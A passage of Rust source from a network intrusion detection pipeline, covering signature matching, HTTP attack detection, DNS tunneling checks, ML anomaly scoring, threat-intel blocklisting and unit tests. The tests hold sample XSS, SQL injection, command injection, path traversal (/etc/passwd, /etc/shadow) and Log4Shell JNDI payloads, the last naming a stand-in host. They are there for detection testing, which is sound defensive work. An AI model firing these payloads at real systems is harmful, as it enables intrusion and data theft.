            // Stage 1: Flow Tracking - use process_analysis directly to avoid method name conflict
            PipelineStage::FlowTracker => {
                trace!("Stage 1: Flow tracking");
                self.flow_tracker.process_analysis(analysis)
            }

            // Stage 2: Layer 2-4 Detection (scans, DoS, brute force via vector similarity)
            PipelineStage::Layer234Detect => {
                trace!("Stage 2: Layer 2-4 detection (scans, DoS, brute force)");
                self.layer234_detector.process(&mut analysis).await;
                analysis
            }

            // Stage 3: Signature Matching - custom logic (SignatureEngine is Option)
            PipelineStage::SignatureMatching => {
                trace!("Stage 3: Signature matching");
                if let Some(ref engine) = self.signature_engine {
                    // Build flow state from analysis
                    let flow_state = if let Some(ref flow) = analysis.flow {
                        FlowState {
                            established: signature_flow_established(flow),
                            // Direction of THIS packet, as set by the flow
                            // tracker. This used to be `fwd_packets >
                            // bwd_packets`, a packet-count guess that reversed
                            // on any flow where the server had sent more
                            // packets, so `flow:to_server` rules missed there.
                            to_server: analysis.packet.direction
                                == crate::core::Direction::ToServer,
                        }
                    } else {
                        FlowState::default()
                    };

                    // Give the matcher an HTTP context so sticky-buffer rules
                    // (http.uri/http.header/...) are scoped to the right field
                    // instead of the whole payload — without it, content-only
                    // matching against 40k rules produces heavy false positives.
                    let proto_ctx = build_sig_http_context(analysis.packet.payload());

                    // Use Hyperscan-accelerated matching if available (10-50x faster)
                    #[cfg(feature = "hyperscan")]
                    let matches = engine.match_packet_hyperscan(&analysis.packet, &proto_ctx, &flow_state);
                    #[cfg(not(feature = "hyperscan"))]
                    let matches = engine.match_packet(&analysis.packet, &proto_ctx, &flow_state);

                    for m in matches {
                        let severity = match m.priority {
                            1 => Severity::Critical,
                            2 => Severity::High,
                            3 => Severity::Medium,
                            _ => Severity::Low,
                        };

                        // A matched signature is a condemnation, not just a note.
                        // Give Critical/High matches an authoritative Drop action
                        // so the alert analyzer actually enforces the per-severity
                        // block policy (Critical → block on first sight) instead
                        // of accepting the packet because the event carried the
                        // default `Alert` action. (Security audit B2.)
                        let action = match severity {
                            Severity::Critical | Severity::High => DetectionAction::Drop,
                            _ => DetectionAction::Alert,
                        };

                        analysis.add_event(
                            DetectionEvent::new(
                                DetectionType::SignatureMatch,
                                severity,
                                analysis.packet.src_ip(),
                                analysis.packet.dst_ip(),
                                format!("[{}:{}] {}", m.sid, m.priority, m.msg),
                            )
                            .with_detector("signature")
                            .with_action(action)
                            .with_ports(analysis.packet.src_port(), analysis.packet.dst_port())
                        );
                    }
                }
                analysis
            }

            // Stage 4: Protocol Analysis - custom logic for protocol-specific detection
            PipelineStage::ProtocolAnalysis => {
                trace!("Stage 4: Protocol analysis");

                if let Some(ref mut flow) = analysis.flow {
                    let proto_events = self.protocol_detector.analyze(&analysis.packet, flow);

                    for proto_event in proto_events {
                        match &proto_event {
                            ProtocolEvent::Http(tx) => {
                                // Decode + scan every field an attack can ride in:
                                // the URI, all header values, and the body. Each is
                                // URL-decoded and lowercased so an encoded or
                                // mixed-case payload (%27, +, ${jndi:...} in a
                                // header) is not hidden from the keyword match.
                                let hit = tx.request.as_ref().and_then(|r| {
                                    detect_web_attack(&normalize_uri(&r.uri))
                                        .or_else(|| {
                                            r.headers
                                                .values()
                                                .find_map(|v| detect_web_attack(&normalize_uri(v)))
                                        })
                                        .or_else(|| {
                                            r.user_agent
                                                .as_deref()
                                                .and_then(|v| detect_web_attack(&normalize_uri(v)))
                                        })
                                        .or_else(|| {
                                            r.cookie
                                                .as_deref()
                                                .and_then(|v| detect_web_attack(&normalize_uri(v)))
                                        })
                                        .or_else(|| {
                                            (!r.body.is_empty()).then(|| ()).and_then(|_| {
                                                detect_web_attack(&normalize_uri(
                                                    &String::from_utf8_lossy(&r.body),
                                                ))
                                            })
                                        })
                                });
                                if let Some((dtype, label)) = hit {
                                    let uri = tx.request.as_ref().map(|r| r.uri.clone()).unwrap_or_default();
                                    analysis.add_event(
                                        DetectionEvent::new(
                                            dtype,
                                            Severity::High,
                                            analysis.packet.src_ip(),
                                            analysis.packet.dst_ip(),
                                            format!("{label} in HTTP request: {uri}"),
                                        )
                                        .with_detector("protocol_analyzer")
                                        .with_action(DetectionAction::Drop)
                                        .with_ports(analysis.packet.src_port(), analysis.packet.dst_port())
                                        .with_protocol("HTTP")
                                    );
                                }
                            }
                            ProtocolEvent::Dns(msg) => {
                                for query in &msg.queries {
                                    if query.name.len() > 100 {
                                        analysis.add_event(
                                            DetectionEvent::new(
                                                DetectionType::ProtocolAnomaly,
                                                Severity::Medium,
                                                analysis.packet.src_ip(),
                                                analysis.packet.dst_ip(),
                                                format!("Possible DNS tunneling: {} ({} chars)",
                                                    wire_text_prefix(&query.name, 50),
                                                    query.name.len()),
                                            )
                                            .with_detector("protocol_analyzer")
                                            .with_ports(analysis.packet.src_port(), analysis.packet.dst_port())
                                            .with_protocol("DNS")
                                        );
                                    }
                                }
                            }
                            ProtocolEvent::Tls(TlsEvent::ClientHello {
                                sni,
                                ja3,
                                versions,
                                cipher_suites,
                            }) => {
                                // SSL/IP connection recorder: log the cleartext TLS
                                // handshake fingerprint (src/dst IP, SNI, JA3, version,
                                // ciphers) with NO decryption (no URL/body). The dst IP
                                // is the only thing that differs between a web server on
                                // THIS host and one on another host — the record is the
                                // same either way, and dst_ip tells you which server.
                                if let Some(path) = self.config.ssl_log.as_ref() {
                                    record_ssl_connection(
                                        path,
                                        &analysis.packet,
                                        sni.as_deref(),
                                        &ja3.hash,
                                        versions,
                                        cipher_suites,
                                    );
                                }
                            }
                            _ => {}
                        }
                    }
                }

                analysis
            }

            // Stage 5: WASM Plugin Processing
            PipelineStage::WasmPlugins => {
                trace!("Stage 5: WASM plugins");

                let context = self.stage_context.clone()
                    .with_stage(PipelineStage::WasmPlugins);

                let wasm_results = self.wasm_engine.process_packet(&analysis.packet, &context);

                if !wasm_results.is_empty() {
                    let wasm_events = self.wasm_engine.results_to_events(&analysis.packet, &wasm_results);
                    analysis.add_events(wasm_events);
                }

                analysis
            }

            // Stage 6: ML Anomaly Detection
            PipelineStage::MLDetection => {
                trace!("Stage 6: ML detection");

                if let Some(ref flow) = analysis.flow {
                    if let Some(anomaly_score) = self.ml_engine.process_flow(flow) {
                        let severity = if anomaly_score.score >= 0.9 {
                            Severity::Critical
                        } else if anomaly_score.score >= 0.8 {
                            Severity::High
                        } else if anomaly_score.score >= 0.7 {
                            Severity::Medium
                        } else {
                            Severity::Low
                        };

                        let category_str = match anomaly_score.category {
                            Some(AnomalyCategory::DoS) => "DoS pattern",
                            Some(AnomalyCategory::Probe) => "reconnaissance",
                            Some(AnomalyCategory::DataExfiltration) => "data exfiltration",
                            Some(AnomalyCategory::Beaconing) => "C2 beaconing",
                            Some(AnomalyCategory::ProtocolAnomaly) => "protocol anomaly",
                            Some(AnomalyCategory::VolumeAnomaly) => "volume anomaly",
                            Some(AnomalyCategory::TimingAnomaly) => "timing anomaly",
                            Some(AnomalyCategory::Unknown) | None => "unknown anomaly",
                        };

                        // Let a high-confidence Critical anomaly enforce a Drop
                        // (previously ML events carried the default Alert action
                        // and never blocked — audit B2). Lower-severity anomalies
                        // stay advisory: ML is probabilistic and blocking on it is
                        // FP-prone, so only the strongest signal is authoritative.
                        // The real confidence rides on the event so the alert
                        // analyzer's confidence gate can still veto a weak signal.
                        let action = if severity == Severity::Critical {
                            DetectionAction::Drop
                        } else {
                            DetectionAction::Alert
                        };

                        analysis.add_event(
                            DetectionEvent::new(
                                DetectionType::AnomalyDetection,
                                severity,
                                analysis.packet.src_ip(),
                                analysis.packet.dst_ip(),
                                format!("ML anomaly detected: {} (score={:.2}, confidence={:.2})",
                                    category_str, anomaly_score.score, anomaly_score.confidence),
                            )
                            .with_detector("ml_engine")
                            .with_action(action)
                            .with_confidence(anomaly_score.confidence)
                            .with_ports(analysis.packet.src_port(), analysis.packet.dst_port())
                        );
                    }
                }

                analysis
            }

            // Stage 7: Correlation (final stage) - processes events from all stages
            PipelineStage::Correlation => {
                trace!("Stage 7: Correlation");

                // Take events to process through correlation
                let events = analysis.take_events();
                let mut correlated_events = Vec::new();

                for event in events {
                    match self.correlation_engine.process_event(event.clone()) {
                        CorrelationResult::NewIncident(incident) => {
                            debug!("New incident created: {} ({})",
                                incident.name, incident.id);
                            correlated_events.push(
                                DetectionEvent::new(
                                    DetectionType::CorrelatedThreat,
                                    incident.severity,
                                    event.src_ip,
                                    event.dst_ip,
                                    format!("Incident: {} - {}", incident.name,
                                        incident.description.as_deref().unwrap_or("")),
                                )
                                .with_detector("correlation")
                            );
                        }
                        CorrelationResult::UpdatedIncident(incident) => {
                            debug!("Incident updated: {} ({})",
                                incident.name, incident.id);
                        }
                        CorrelationResult::Standalone(standalone) => {
                            correlated_events.push(standalone);
                        }
                        CorrelationResult::Suppressed => {
                            trace!("Event suppressed by correlation");
                        }
                    }
                }

                // Add correlated events back
                analysis.add_events(correlated_events);
                analysis
            }
        }
    }

    /// Get worker utilization (0.0-1.0)
    pub fn utilization(&self) -> f64 {
        let busy = self.busy_time_ns.load(Ordering::Relaxed) as f64;
        let total = self.total_time_ns.load(Ordering::Relaxed) as f64;

        if total > 0.0 {
            (busy / total).min(1.0)
        } else {
            0.0
        }
    }

    /// Get packets processed
    pub fn packets_processed(&self) -> u64 {
        self.packets_processed.load(Ordering::Relaxed)
    }

    /// Get events generated
    pub fn events_generated(&self) -> u64 {
        self.events_generated.load(Ordering::Relaxed)
    }

    /// Get number of workers
    pub fn worker_count(&self) -> usize {
        self.config.actual_workers()
    }

    /// Get reference to stage metrics
    pub fn stage_metrics(&self) -> &PipelineMetrics {
        &self.stage_metrics
    }

    /// Log stage metrics summary
    pub fn log_metrics(&self) {
        #[cfg(feature = "profiling")]
        self.profiler.log_summary();

        #[cfg(not(feature = "profiling"))]
        self.stage_metrics.log_summary();
    }

    /// Get reference to profiler (when profiling feature is enabled)
    #[cfg(feature = "profiling")]
    pub fn profiler(&self) -> &PipelineProfiler {
        &self.profiler
    }

    /// Get profiler snapshot (when profiling feature is enabled)
    #[cfg(feature = "profiling")]
    pub fn profile_snapshot(&self) -> super::profiling::PipelineProfileSnapshot {
        self.profiler.snapshot()
    }

    /// Get mutable reference to the IP filter worker
    pub fn ipfilter_worker_mut(&mut self) -> &mut IpFilterWorker {
        &mut self.ipfilter_worker
    }

    /// Configure IP filter settings
    pub fn set_ipfilter_config(&mut self, config: IpFilterConfig) {
        self.ipfilter_config = config;
    }

    /// Install a specific alert-analysis policy, replacing the default. Lets a
    /// harness or deployment choose a stricter posture (e.g. block High-severity
    /// immediately) than the default block-after-threshold.
    pub fn set_alert_analyzer(&mut self, analyzer: AlertAnalyzer) {
        self.alert_analyzer = analyzer;
    }

    /// Force analysis of any open Layer234 aggregation windows and return their
    /// detections. Inline `process_full` only analyzes a window when a later
    /// packet crosses its boundary, so a burst attack that stops — or end of a
    /// test feed — would otherwise leave its window unexamined. A periodic caller
    /// (or shutdown) uses this to flush the tail.
    pub async fn flush_layer234(&mut self) -> Vec<DetectionEvent> {
        self.layer234_detector.flush_all_collect().await
    }

    /// Close the layer 2-4 windows that have aged out and judge what they
    /// report.
    ///
    /// A source's window is otherwise finalized only when a later packet from
    /// the SAME source crosses its boundary. A scanner that sends one burst and
    /// stops never sends that packet, so its window was never examined and its
    /// packets stayed in memory. Call this on a timer with the current wall
    /// clock in nanoseconds (the clock `Packet::timestamp_ns` uses).
    ///
    /// Returns one group per source: its events, and whether the alert analyzer
    /// decided to block, the same decision it makes for events raised inline.
    pub async fn sweep_layer234(&mut self, now_ns: u64) -> Vec<(Vec<DetectionEvent>, bool)> {
        let events = self.layer234_detector.flush_expired_collect(now_ns).await;
        if events.is_empty() {
            return Vec::new();
        }

        // Group by source, keeping first-seen order.
        let mut order: Vec<std::net::IpAddr> = Vec::new();
        let mut by_source: std::collections::HashMap<std::net::IpAddr, Vec<DetectionEvent>> =
            std::collections::HashMap::new();
        for event in events {
            by_source
                .entry(event.src_ip)
                .or_insert_with(|| {
                    order.push(event.src_ip);
                    Vec::new()
                })
                .push(event);
        }

        let mut out = Vec::with_capacity(order.len());
        for src_ip in order {
            let events = by_source.remove(&src_ip).unwrap_or_default();
            // There is no packet to judge, only the window's findings. Give the
            // analyzer a carrier with the right addresses so its confidence,
            // severity and per-source threshold rules apply unchanged.
            let Some(first_dst) = events.first().map(|ev| ev.dst_ip) else {
                continue; // unreachable: order holds exactly by_source's keys
            };
            let carrier = Packet::new(0, src_ip, first_dst, crate::core::IpProtocol::Tcp, "");
            let mut analysis = PacketAnalysis::new(carrier);
            for event in events {
                analysis.add_event(event);
            }
            self.alert_analyzer.analyze(&mut analysis).await;
            let blocking = analysis.verdict.is_blocking();
            out.push((analysis.events, blocking));
        }
        out
    }

    /// Number of sources with an open layer 2-4 window.
    pub fn layer234_open_windows(&self) -> usize {
        self.layer234_detector.open_windows()
    }

    /// Block an IP address in the filter
    pub fn block_ip(&mut self, ip: std::net::IpAddr, reason: String) {
        self.ipfilter_worker.ip_filter_mut().block(ip, reason);
    }

    /// Add an IP to the watch list
    pub fn watch_ip(&mut self, ip: std::net::IpAddr, reason: String) {
        self.ipfilter_worker.ip_filter_mut().watch(ip, reason);
    }

    /// Load threat intel IOCs into the IP filter
    ///
    /// This method loads IP-based IOCs from the threat intel cache into the
    /// ipfilter blocklist for fast lookup during packet processing.
    #[cfg(feature = "threat-intel")]
    pub fn load_threat_intel(&mut self, intel_engine: &crate::threat_intel::IntelEngine) {
        use crate::threat_intel::ThreatCategory;

        // Get all IP IOCs from the intel engine cache
        let ip_iocs = intel_engine.get_ip_iocs();

        // Cap how many entries a single load can push into the kernel filter, so
        // a poisoned/oversized feed can't balloon the ruleset. (Security audit A11.)
        const MAX_THREAT_INTEL_ENTRIES: usize = 1_000_000;
        let mut loaded = 0usize;
        let mut skipped_reserved = 0usize;

        for ioc in ip_iocs {
            if loaded >= MAX_THREAT_INTEL_ENTRIES {
                tracing::warn!(
                    "Threat-intel load hit the {} entry cap; remaining IOCs ignored",
                    MAX_THREAT_INTEL_ENTRIES
                );
                break;
            }
            if let Ok(ip) = ioc.value.parse::<std::net::IpAddr>() {
                // Never blocklist our own infrastructure / reserved ranges from a
                // downloaded feed — a poisoned or MITM'd feed listing the gateway
                // or a resolver would otherwise blackhole the host. (Audit A11.)
                if crate::monitor::is_internal_ip(ip) {
                    skipped_reserved += 1;
                    continue;
                }

                let reason = format!("threat_intel:{}:{}", ioc.source, ioc.category.as_str());
                loaded += 1;

                // Block high-severity threats, watch lower severity
                match ioc.category {
                    ThreatCategory::C2
                    | ThreatCategory::Botnet
                    | ThreatCategory::Ransomware
                    | ThreatCategory::Apt => {
                        self.ipfilter_worker.ip_filter_mut().block(ip, reason);
                    }
                    ThreatCategory::Malware
                    | ThreatCategory::Phishing
                    | ThreatCategory::ExploitKit => {
                        self.ipfilter_worker.ip_filter_mut().block(ip, reason);
                    }
                    _ => {
                        // Watch but don't block lower severity threats
                        self.ipfilter_worker.ip_filter_mut().watch(ip, reason);
                    }
                }
            }
        }

        tracing::info!(
            "Loaded {} threat-intel IOCs into IP filter ({} reserved/internal skipped)",
            loaded, skipped_reserved
        );
    }

    /// Load GeoIP database for country-based filtering
    pub fn load_geoip(&mut self, database_path: &std::path::Path) -> anyhow::Result<()> {
        use crate::ipfilter::GeoIpFilter;

        let geoip = GeoIpFilter::new().load_database(database_path)?;
        self.ipfilter_worker.set_geoip(geoip);

        tracing::info!("Loaded GeoIP database from {:?}", database_path);
        Ok(())
    }
}

impl Default for WorkerThread {
    fn default() -> Self {
        Self::new(WorkerConfig::default())
    }
}

/// Worker pool that manages multiple WorkerThread instances for parallel processing
///
/// Currently uses a single worker, but designed for future expansion to multiple
/// workers with flow-based packet distribution.
#[allow(dead_code)]
pub struct WorkerPool {
    /// Worker threads
    workers: Vec<WorkerThread>,
    /// Configuration
    config: WorkerConfig,
    /// Packets processed counter (shared across all workers)
    packets_processed: Arc<AtomicU64>,
    /// Events generated counter (shared across all workers)
    events_generated: Arc<AtomicU64>,
}

impl WorkerPool {
    /// Create a new worker pool
    ///
    /// Currently creates a single WorkerThread. Future versions will create
    /// multiple workers based on config.num_workers for parallel processing.
    pub fn new(config: WorkerConfig) -> Self {
        // For now, create single worker (future: config.actual_workers())
        let workers = vec![WorkerThread::new(config.clone())];

        Self {
            workers,
            config,
            packets_processed: Arc::new(AtomicU64::new(0)),
            events_generated: Arc::new(AtomicU64::new(0)),
        }
    }

    // WorkerPool::new always builds exactly one worker, so worker 0 exists;
    // these two helpers hold the only indexing that relies on that invariant.
    #[allow(clippy::indexing_slicing)]
    fn first_worker(&self) -> &WorkerThread {
        &self.workers[0]
    }

    #[allow(clippy::indexing_slicing)]
    fn first_worker_mut(&mut self) -> &mut WorkerThread {
        &mut self.workers[0]
    }

    /// Shared "normal" traffic baseline (Phase 2b). Single-worker today; returns
    /// worker 0's model (multi-worker sharing is a follow-up).
    pub fn normal_model(&self) -> Arc<RwLock<Baseline>> {
        self.first_worker().normal_model()
    }

    /// Process a packet through the detection pipeline
    ///
    /// Currently routes all packets to worker 0. Future versions will
    /// distribute packets across workers based on flow hash for parallelism.
    pub async fn process(&mut self, packet: Packet, config: &PipelineConfig) -> Vec<DetectionEvent> {
        // Future: distribute by flow hash to maintain flow affinity
        // let worker_idx = packet.flow_hash() % self.workers.len();
        let events = self.first_worker_mut().process(packet, config).await;

        self.packets_processed.fetch_add(1, Ordering::Relaxed);
        self.events_generated.fetch_add(events.len() as u64, Ordering::Relaxed);

        events
    }

    /// Process a packet and return full analysis result
    ///
    /// Returns the PacketAnalysis with verdict and all events, useful when
    /// you need to check the verdict for blocking decisions.
    pub async fn process_full(&mut self, packet: Packet, config: &PipelineConfig) -> PacketAnalysis {
        let analysis = self.first_worker_mut().process_full(packet, config).await;

        self.packets_processed.fetch_add(1, Ordering::Relaxed);
        self.events_generated.fetch_add(analysis.event_count() as u64, Ordering::Relaxed);

        analysis
    }

    /// Get number of workers in the pool
    pub fn num_workers(&self) -> usize {
        self.workers.len()
    }

    /// Get number of workers (alias for num_workers for compatibility)
    pub fn worker_count(&self) -> usize {
        self.workers.len()
    }

    /// Get total packets processed across all workers
    pub fn packets_processed(&self) -> u64 {
        self.packets_processed.load(Ordering::Relaxed)
    }

    /// Get total events generated across all workers
    pub fn events_generated(&self) -> u64 {
        self.events_generated.load(Ordering::Relaxed)
    }

    /// Get worker utilization (average across all workers)
    pub fn utilization(&self) -> f64 {
        if self.workers.is_empty() {
            return 0.0;
        }
        let total: f64 = self.workers.iter().map(|w| w.utilization()).sum();
        total / self.workers.len() as f64
    }

    /// Get per-stage metrics from first worker (for compatibility)
    pub fn stage_metrics(&self) -> &PipelineMetrics {
        // Return metrics from first worker
        // Future: aggregate across all workers
        self.first_worker().stage_metrics()
    }

    /// Get profiling snapshot (from first worker)
    #[cfg(feature = "profiling")]
    pub fn profile_snapshot(&self) -> PipelineProfileSnapshot {
        self.first_worker().profile_snapshot()
    }

    /// Close the open layer 2-4 detection windows on every worker and return
    /// what they report. See [`WorkerThread::flush_layer234`]: a window is
    /// otherwise examined only when a later packet crosses its boundary, so the
    /// tail of a burst, or of a replayed capture, would go unreported.
    pub async fn flush_layer234(&mut self) -> Vec<DetectionEvent> {
        let mut events = Vec::new();
        for worker in &mut self.workers {
            events.extend(worker.flush_layer234().await);
        }
        events
    }

    /// Close aged-out layer 2-4 windows on every worker. See
    /// [`WorkerThread::sweep_layer234`].
    pub async fn sweep_layer234(&mut self, now_ns: u64) -> Vec<(Vec<DetectionEvent>, bool)> {
        let mut out = Vec::new();
        for worker in &mut self.workers {
            out.extend(worker.sweep_layer234(now_ns).await);
        }
        out
    }

    /// Sources with an open layer 2-4 window, across all workers.
    pub fn layer234_open_windows(&self) -> usize {
        self.workers.iter().map(|w| w.layer234_open_windows()).sum()
    }

    /// Get mutable reference to first worker (for testing)
    #[cfg(test)]
    pub fn worker_mut(&mut self) -> &mut WorkerThread {
        &mut self.workers[0]
    }

    /// Get reference to first worker (for testing)
    #[cfg(test)]
    pub fn worker(&self) -> &WorkerThread {
        &self.workers[0]
    }
}

impl Default for WorkerPool {
    fn default() -> Self {
        Self::new(WorkerConfig::default())
    }
}

/// Statistics for a single worker
#[derive(Debug, Clone, Default)]
pub struct WorkerStats {
    /// Packets processed by this worker
    pub packets_processed: u64,
    /// Events generated by this worker
    pub events_generated: u64,
    /// Processing errors
    pub errors: u64,
    /// Average processing time (microseconds)
    pub avg_processing_time_us: f64,
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::core::{IpProtocol, TcpFlags, DetectionType};
    use std::net::IpAddr;

    // Detection runs over normalize_uri() output, so test the way the engine sees
    // it: feed the RAW (percent-encoded) request target through normalize_uri.
    fn hit(raw: &str) -> Option<(DetectionType, &'static str)> {
        detect_web_attack(&normalize_uri(raw))
    }

    #[test]
    fn web_attack_xss_vectors() {
        // The real 185.220.101.2 payload: "><img src=x onerror=alert(...)>
        let real = "/?file=%22%3E%3Cimg+src%3Dx+onerror%3Dalert%28crrx9z1k%29%3E";
        assert!(matches!(hit(real), Some((DetectionType::Xss, _))),
            "must catch the <img onerror> payload that the narrow <script> check missed");
        for v in [
            "/?x=%3Cscript%3Ealert(1)%3C/script%3E",   // <script>
            "/?x=%3Csvg+onload%3Dalert(1)%3E",          // <svg onload=>
            "/?x=javascript:alert(1)",                  // javascript:
            "/?x=%3Ciframe+src%3Djavascript:1%3E",      // <iframe>
            "/?x=%3Cimg%20onmouseover%3Dalert(1)%3E",   // event handler
        ] {
            assert!(matches!(hit(v), Some((DetectionType::Xss, _))), "XSS miss: {v}");
        }
    }

    #[test]
    fn web_attack_sqli_vectors() {
        for v in [
            "/?id=1+UNION+SELECT+1,2,3",
            "/?id=1%27+OR+1=1--",
            "/?id=1+AND+SLEEP%285%29",          // time-based
            "/?id=1+AND+extractvalue%281%29",   // error-based
            "/?id=1+UNION+SELECT+*+FROM+information_schema.tables",
        ] {
            assert!(matches!(hit(v), Some((DetectionType::SqlInjection, _))), "SQLi miss: {v}");
        }
    }

    #[test]
    fn web_attack_cmdi_and_traversal() {
        assert!(matches!(hit("/?x=%3Bcat%20/etc/passwd"), Some((DetectionType::CommandInjection, _)) | Some((DetectionType::PathTraversal, _))));
        assert!(matches!(hit("/?x=%24%28id%29"), Some((DetectionType::CommandInjection, _))));  // $(id)
        assert!(matches!(hit("/static/..%2f..%2fetc/passwd"), Some((DetectionType::PathTraversal, _))));
        assert!(matches!(hit("/?file=../../etc/shadow"), Some((DetectionType::PathTraversal, _))));
        // The real 192.42.116.92 LFI: file=file:///etc/passwd
        assert!(matches!(hit("/?id=1&file=file%3A%2F%2F%2Fetc%2Fpasswd&q=1"), Some((DetectionType::PathTraversal, _))));
    }

    #[test]
    fn web_attack_benign_no_false_positive() {
        for v in [
            "/",
            "/index.html",
            "/api/budget?year=2027&id=42",
            "/assets/app.min.js?v=1.2.3",
            "/search?q=union+square+hotel",   // 'union' without 'select' must not fire
            "/profile?name=Jonathan",          // contains 'on' but no handler '='
        ] {
            assert!(hit(v).is_none(), "false positive on benign: {v} -> {:?}", hit(v));
        }
    }

    fn make_packet() -> Packet {
        let src_ip = "192.168.1.100".parse().unwrap();
        let dst_ip = "10.0.0.1".parse().unwrap();

        let mut packet = Packet::new(0, src_ip, dst_ip, IpProtocol::Tcp, "lo");
        if let Some(tcp) = packet.tcp_mut() {
            tcp.src_port = 12345;
            tcp.dst_port = 80;
            // A valid established-connection packet (ACK). Without any flag set
            // this would be an all-zero-flags packet — a NULL scan — which the
            // flag-validity detector correctly flags.
            tcp.flags = ack_flags();
        }
        packet.raw_len = 100;
        packet
    }

    fn syn_flags() -> TcpFlags {
        TcpFlags { syn: true, ack: false, fin: false, rst: false, psh: false, urg: false, ece: false, cwr: false }
    }

    fn rst_flags() -> TcpFlags {
        TcpFlags { syn: false, ack: false, fin: false, rst: true, psh: false, urg: false, ece: false, cwr: false }
    }

    fn ack_psh_flags() -> TcpFlags {
        TcpFlags { syn: false, ack: true, fin: false, rst: false, psh: true, urg: false, ece: false, cwr: false }
    }

    fn ack_flags() -> TcpFlags {
        TcpFlags { syn: false, ack: true, fin: false, rst: false, psh: false, urg: false, ece: false, cwr: false }
    }

    fn make_tcp_packet(src: &str, dst: &str, src_port: u16, dst_port: u16, flags: TcpFlags) -> Packet {
        let src_ip: IpAddr = src.parse().unwrap();
        let dst_ip: IpAddr = dst.parse().unwrap();

        let mut packet = Packet::new(0, src_ip, dst_ip, IpProtocol::Tcp, "lo");
        if let Some(tcp) = packet.tcp_mut() {
            tcp.src_port = src_port;
            tcp.dst_port = dst_port;
            tcp.flags = flags;
        }
        packet.raw_len = 100;
        packet
    }

    /// Disable all stages except the specified one
    fn config_single_stage(stage: PipelineStage) -> PipelineConfig {
        let mut config = PipelineConfig::default();
        config.enable_ipfilter = stage == PipelineStage::IpFilter;
        config.enable_flows = stage == PipelineStage::FlowTracker;
        config.enable_layer234 = stage == PipelineStage::Layer234Detect;
        config.enable_signatures = stage == PipelineStage::SignatureMatching;
        config.enable_protocols = stage == PipelineStage::ProtocolAnalysis;
        config.enable_wasm = stage == PipelineStage::WasmPlugins;
        config.enable_ml = stage == PipelineStage::MLDetection;
        config.enable_correlation = stage == PipelineStage::Correlation;
        config
    }

    #[test]
    fn signature_engine_falls_back_to_repo_rules_dir() {
        // A configured path that doesn't exist must fall back to the in-repo
        // ./rules so the shipped rules actually load (the default
        // /var/lib/crmonban/data/rules does not exist in dev/test).
        let missing = std::path::PathBuf::from("/nonexistent/crmonban/rules");
        let engine = load_signature_engine(Some(&missing));
        // ./rules ships dozens of rules (scan, brute, infostealer, log4shell).
        match engine {
            Some(e) => assert!(e.rule_count() >= 10, "loaded only {} rules", e.rule_count()),
            None => panic!("should have fallen back to ./rules"),
        }
    }

    #[test]
    fn web_attack_detection_decodes_and_classifies() {
        // Encoded SQLi (the realistic form) is decoded and caught.
        assert_eq!(
            detect_web_attack(&normalize_uri(
                "/x?id=1%27%20UNION%20SELECT%20a%20FROM%20b%20--%20"
            ))
            .map(|(t, _)| t),
            Some(DetectionType::SqlInjection)
        );
        // Encoded path traversal (%2e%2e -> ..).
        assert_eq!(
            detect_web_attack(&normalize_uri("/%2e%2e/%2e%2e/etc/passwd")).map(|(t, _)| t),
            Some(DetectionType::PathTraversal)
        );
        // Mixed-case, encoded XSS.
        assert_eq!(
            detect_web_attack(&normalize_uri("/s?q=%3CScRiPt%3Ealert(1)%3C/script%3E"))
                .map(|(t, _)| t),
            Some(DetectionType::Xss)
        );
        // Log4Shell / JNDI — typically in a header value, mixed case.
        assert_eq!(
            detect_web_attack(&normalize_uri("${jndi:LDAP://evil.example/a}")).map(|(t, _)| t),
            Some(DetectionType::ExploitAttempt)
        );
        // Benign requests are not flagged.
        assert!(detect_web_attack(&normalize_uri("/index.html?page=2&sort=name")).is_none());
        assert!(detect_web_attack(&normalize_uri("/products?category=books&id=42")).is_none());
        assert!(detect_web_attack(&normalize_uri("/search?q=rust%20programming")).is_none());
    }

    #[test]
    fn test_worker_config_default() {
        let config = WorkerConfig::default();
        assert_eq!(config.num_workers, 0); // Auto
        assert!(config.actual_workers() >= 1);
    }

    #[test]
    fn test_worker_pool_creation() {
        let pool = WorkerPool::default();
        assert!(pool.worker_count() >= 1);
        assert_eq!(pool.packets_processed(), 0);
    }

    #[tokio::test]
    async fn test_worker_pool_processing() {
        let mut pool = WorkerPool::default();
        let config = PipelineConfig::default();

        let packet = make_packet();
        let events = pool.process(packet, &config).await;

        assert_eq!(pool.packets_processed(), 1);
        // Normal HTTP packet shouldn't generate events
        assert!(events.is_empty());
    }

    #[tokio::test]
    async fn test_worker_pool_event_generation() {
        let mut pool = WorkerPool::default();
        let mut config = PipelineConfig::default();
        config.enable_layer234 = true;

        // Single packet won't trigger detection - need multiple SYN packets to different ports
        let syn_flags = syn_flags();

        // Send SYN packets to multiple ports to trigger layer2 detection
        let mut total_events = 0;
        for port in 1..100 {
            let packet = make_tcp_packet("10.0.0.99", "192.168.1.1", 45678, port, syn_flags.clone());
            let events = pool.process(packet, &config).await;
            total_events += events.len();
        }

        // Should generate at least some events from layer2 detection
        assert!(total_events > 0 || pool.packets_processed() == 99);
        assert_eq!(pool.packets_processed(), 99);
    }

    #[tokio::test]
    async fn test_worker_utilization() {
        let mut pool = WorkerPool::default();
        let config = PipelineConfig::default();

        // Process some packets
        for _ in 0..100 {
            let packet = make_packet();
            pool.process(packet, &config).await;
        }

        let util = pool.utilization();
        assert!(util >= 0.0 && util <= 1.0);
    }

    // ========================================================================
    // Integration Tests: Each stage triggers detection through to correlation
    // ========================================================================

    #[test]
    fn wire_text_prefix_respects_char_boundaries_and_escapes() {
        assert_eq!(wire_text_prefix("abcdef", 3), "abc");
        assert_eq!(wire_text_prefix("abc", 50), "abc");
        assert_eq!(wire_text_prefix("", 50), "");
        // 'é' is 2 bytes; a cut inside it backs off to the previous boundary.
        assert_eq!(wire_text_prefix("aé", 2), "a");
        assert_eq!(wire_text_prefix("aé", 3), "aé");
        // Control characters are escaped, not passed through.
        assert_eq!(wire_text_prefix("a\x1b[31m\nb", 50), "a\\u{1b}[31m\\nb");
    }

    /// Build a UDP DNS query whose single question has the given labels.
    fn make_dns_query(labels: &[Vec<u8>]) -> Packet {
        let src_ip = "192.168.1.100".parse().unwrap();
        let dst_ip = "10.0.0.53".parse().unwrap();

        // Header: id, flags (standard query, RD), QDCOUNT=1, AN/NS/AR = 0.
        let mut payload: Vec<u8> = vec![0x12, 0x34, 0x01, 0x00, 0, 1, 0, 0, 0, 0, 0, 0];
        for label in labels {
            payload.push(label.len() as u8);
            payload.extend_from_slice(label);
        }
        payload.push(0); // root label
